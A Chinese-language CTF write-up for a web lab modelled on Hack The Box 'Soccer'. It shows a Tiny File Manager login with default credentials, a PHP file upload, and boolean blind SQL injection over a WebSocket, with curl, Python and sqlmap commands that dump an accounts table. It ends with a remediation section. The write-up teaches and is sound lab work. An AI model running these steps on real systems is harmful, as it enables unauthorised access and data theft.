# Soccer — 完整题解

<!-- TTP-WRITEUP:COMMON:BEGIN -->
## 环境与复现范围

Soccer 是一个以城市足球俱乐部为背景的 Web Lab。公开站点由 Nginx 提供服务；独立的支持者站点由 Express 提供服务，并通过 WebSocket 验证票券。当前 TryToPwn 版本将原机 Web 路径保留为一条连续的学习链：文件管理器入口、虚拟主机发现、支持者票务流程、WebSocket 数据库查询。

访问前将靶机 IP 映射到 `soccer.trytopwn.test`，然后打开 `http://soccer.trytopwn.test:8080/`。在后续枚举发现第二个虚拟主机后，再将 `soc-player.soccer.trytopwn.test` 映射到同一靶机 IP。浏览器需要能够访问 TCP 9091 上的 WebSocket 服务。

**与原版 HTB 的差异：** 原版 Soccer 的 WebSocket SQL 注入用于读取 `player` 账户的 SSH 凭据，之后还有 SSH 和 `doas/dstat` Linux 提权。本 Lab 刻意限制为 Web-only：保留真实 Tiny File Manager、Nginx 虚拟主机、Express、WebSocket 和 MariaDB 查询路径，但将版本化 Flag 放入真实 `accounts.goal` 字段，通过同一个盲注通道取得，不要求 SSH 或 Root。

原始票务应用的私有源码不可用。Tiny File Manager 2.4.3 使用固定上游提交；俱乐部页面、赛事数据和支持者账户流程是基于公开可观察行为的重建。赛事列表为本 Lab 自行维护的示例数据，不声称与原版比赛内容完全相同。

## 资料来源

- [Hack The Box — Soccer](https://www.hackthebox.com/machines/Soccer)
- [0xdf — HTB: Soccer](https://0xdf.gitlab.io/2023/06/10/htb-soccer.html)
- [Tiny File Manager 2.4.3](https://github.com/prasathmani/tinyfilemanager/releases/tag/2.4.3)
- [OWASP — SQL Injection](https://owasp.org/www-community/attacks/SQL_Injection)
<!-- TTP-WRITEUP:COMMON:END -->

<!-- TTP-WRITEUP:STAGE:BEGIN web-flag -->
## Web Flag：从俱乐部文件管理器到票务数据库

### 公开站点与文件管理器

先访问公开俱乐部主页，确认它是一个以赛事资讯为主的静态站点。目录枚举会发现 `/tiny/`，这里运行着真实的 Tiny File Manager 2.4.3，而不是本 Lab 自行编写的模拟文件管理器。

该版本沿用供应商默认账户。使用公开文档中的默认管理员凭据登录后，可以看到文件管理器的目录浏览与上传界面。原机的初始入口依赖默认凭据，因此应将其视为部署配置错误，而不是一个需要复杂密码破解的漏洞。

### 上传 PHP 文件并确认执行上下文

文件管理器允许将文件上传到 Web 可访问的 `uploads` 目录。为避免不必要的反连操作，可以上传一个只输出 Nginx 配置的 PHP 文件：

~~~php
<?php
header('Content-Type: text/plain');
echo file_get_contents('/etc/nginx/conf.d/soccer.conf');
~~~

Tiny File Manager 2.4.3 的默认管理员凭据为 `admin` / `admin@123`。也可以用 HTTP 请求复现登录与上传过程：

~~~bash
curl -sS -L -c fm.cookies -b fm.cookies \
  -H 'Host: soccer.trytopwn.test' \
  -d 'fm_usr=admin&fm_pwd=admin%40123' \
  http://TARGET_IP:8080/tiny/index.php

curl -sS -L -c fm.cookies -b fm.cookies \
  -H 'Host: soccer.trytopwn.test' \
  -F 'fullpath=audit.php' \
  -F 'file=@audit.php;type=application/x-php' \
  'http://TARGET_IP:8080/tiny/index.php?p='
~~~

随后访问上传文件：

~~~bash
curl -sS -H 'Host: soccer.trytopwn.test' http://TARGET_IP:8080/tiny/uploads/audit.php
~~~

如果 PHP 文件被执行，响应将返回当前 Nginx 虚拟主机配置。该行为证明上传目录位于 PHP 可执行的 Web 路径中，并且上传文件以 Web 服务账户的权限运行。

### 从 Nginx 配置发现第二个虚拟主机

检查返回的配置，可以看到公开站点之外还有一个 `soc-player.soccer.trytopwn.test` 虚拟主机。该主机把 HTTP 请求代理到本机的 Node.js 服务；配置和应用页面还会揭示票务 WebSocket 服务使用 TCP 9091。

将 `soc-player.soccer.trytopwn.test` 也映射到靶机 IP，再访问该虚拟主机：

~~~text
TARGET_IP soccer.trytopwn.test soc-player.soccer.trytopwn.test
~~~

它提供与公开俱乐部主页相同的整体页面风格，并增加 Match、Register 和 Login 等支持者入口。Match 页面展示比赛数据；注册账户后，系统会签发一张独立的支持者票券，并把用户带到票券检查页面。

### 观察票券检查的 WebSocket 请求

登录后打开 Ticket Office。页面会显示账户获得的票券 ID。点击检查时，浏览器并不发送普通的 HTTP 表单请求，而是连接到 TCP 9091 的 WebSocket 服务，并发送 JSON 消息：

~~~json
{"id":"86881"}
~~~

服务端根据查询结果只返回两种业务响应：`Ticket Exists` 或 `Ticket Doesn't Exist`。这意味着即使响应中没有回显数据库内容，仍然可以利用“存在/不存在”的差异，向数据库提出真假问题。

### 验证布尔盲注

先用一个永远为真的条件和一个永远为假的条件比较响应。示意请求如下：

~~~json
{"id":"0 OR 1=1"}
~~~

~~~json
{"id":"0 OR 1=2"}
~~~

前者会让票券查询返回记录，后者则不会。响应差异形成布尔盲注（Boolean-based Blind SQL Injection）预言机。可以使用已经登录的浏览器会话 Cookie 直接验证：

~~~python
import json
import websocket

ws = websocket.create_connection(
    "ws://soc-player.soccer.trytopwn.test:9091",
    header=["Cookie: soccer.sid=<你的登录会话值>"]
)
for value in ("0 OR 1=1", "0 OR 1=2"):
    ws.send(json.dumps({"id": value}))
    print(ws.recv())
ws.close()
~~~

预期分别得到 `Ticket Exists` 与 `Ticket Doesn't Exist`。关键并不是 WebSocket 本身不安全，而是服务端把客户端提供的 `id` 直接拼接进 SQL 语句，没有先验证它是整数，也没有使用参数绑定。

### 读取目标账户的 Flag

当前 Lab 将版本化 Flag 保存在 MariaDB 的 `soccer_db.accounts` 表中，目标记录为 `player`。可以使用支持 WebSocket 的 SQL 注入工具，并附带当前登录会话 Cookie：

~~~bash
sqlmap -u 'ws://soc-player.soccer.trytopwn.test:9091' \
  --data='{"id":"1234"}' \
  -H 'Cookie: soccer.sid=<你的登录会话值>' \
  --dbms=mysql --batch --level=5 --risk=3 \
  -D soccer_db -T accounts -C username,goal --dump
~~~

如果使用自写客户端，则根据真假响应逐字符提取 `accounts.goal`。本质上，每次请求都在询问某个子查询条件是否成立；当条件为真时，服务端返回 `Ticket Exists`，否则返回 `Ticket Doesn't Exist`。

使用 sqlmap 时，连接地址是 `ws://soc-player.soccer.trytopwn.test:9091`，JSON 注入参数是 `id`。由于当前重建版本要求先登录，自动化工具还必须携带已登录会话的 Cookie。也可以直接使用 Python WebSocket 客户端：每次发送一条 JSON 消息，读取返回文本，并根据真假结果执行字符二分搜索。

在本 Lab 中需要读取的是 `accounts.goal`，而不是原版 HTB 的明文密码字段。提取完成后，提交完整的 Web Flag。Flag 由发布脚本生成，写入 MariaDB 初始化种子，并与 Challenge 答案保持一致；运行时没有通过环境变量注入，也不存在独立的 `user.txt`。

### 漏洞根因与修复

服务端执行的查询本质上是 `SELECT id FROM tickets WHERE id = <客户端输入>`。当输入直接进入 SQL 语法时，攻击者可以改变原本只应匹配单个票号的查询条件。由于接口只返回是否存在，攻击者无法直接看到查询结果，但仍可通过条件真假逐步推断其他表中的数据。

正确修复应先将票号解析为整数，并通过参数绑定执行查询，例如 `SELECT id FROM tickets WHERE id = ?`。不能把字符串过滤或前端输入框的 `inputmode=numeric` 当作 SQL 注入防护。WebSocket 消息也必须经过服务端结构校验；认证 Session 只决定谁能连接，不会自动让 SQL 查询变安全。

文件管理器方面，应更改供应商默认凭据，并避免在可执行 Web 根目录中保存用户上传文件。上传处理应限制文件类型、校验内容，并将文件放入不可执行的隔离目录。
<!-- TTP-WRITEUP:STAGE:END web-flag -->
